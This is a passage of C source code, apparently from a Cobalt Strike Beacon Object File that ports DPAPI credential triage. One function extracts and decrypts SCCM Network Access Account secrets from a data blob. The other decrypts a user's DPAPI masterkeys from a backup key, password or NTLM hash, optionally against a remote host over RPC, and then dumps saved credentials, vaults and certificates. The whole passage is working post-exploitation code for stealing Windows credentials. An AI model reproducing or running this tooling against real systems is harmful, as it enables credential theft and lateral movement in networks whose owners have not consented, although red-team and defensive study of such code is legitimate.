            int ps = array_index_of(data + pos, data_len - pos,
                                    (const BYTE*)PS_PREFIX, sizeof(PS_PREFIX) - 1);
            if (ps < 0) break;
            int hex_start = pos + ps + (sizeof(PS_PREFIX) - 1);

            int se = array_index_of(data + hex_start, data_len - hex_start,
                                    (const BYTE*)PS_SUFFIX, sizeof(PS_SUFFIX) - 1);
            if (se <= 0) break;

            char* hex = (char*)intAlloc(se + 1);
            if (!hex) break;
            memcpy(hex, data + hex_start, se);
            hex[se] = '\0';

            sccm_decrypt_naa_blob(hex, LABELS[b], cache);
            intFree(hex);

            pos = hex_start + se + (sizeof(PS_SUFFIX) - 1);
        }
    }

    if (accounts == 0)
        BeaconPrintf(CALLBACK_OUTPUT, "\n[x] No \"NetworkAccessAccount\" match found!\n");

    intFree(data);
    return (accounts > 0);
}

BOOL triage_user_full(MASTERKEY_CACHE* cache,
                      const BYTE* pvk, int pvk_len,
                      const char* password, const char* ntlm,
                      const char* credkey, BOOL use_rpc,
                      const wchar_t* target, const wchar_t* server,
                      BOOL show_all) {
    /* Full user triage: masterkeys + creds + vaults + certs */
    triage_user_masterkeys(cache, pvk, pvk_len, password, ntlm,
                           credkey, use_rpc, target, server, FALSE, NULL);

    if (cache->count == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[!] No masterkeys decrypted - cannot proceed with triage\n");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] --- User Credentials ---\n");
    triage_user_creds(cache, target, server, FALSE);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] --- User Vaults ---\n");
    triage_user_vaults(cache, target, server);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] --- User Certificates ---\n");
    triage_user_certs(cache, target, server, show_all);

    return TRUE;
}

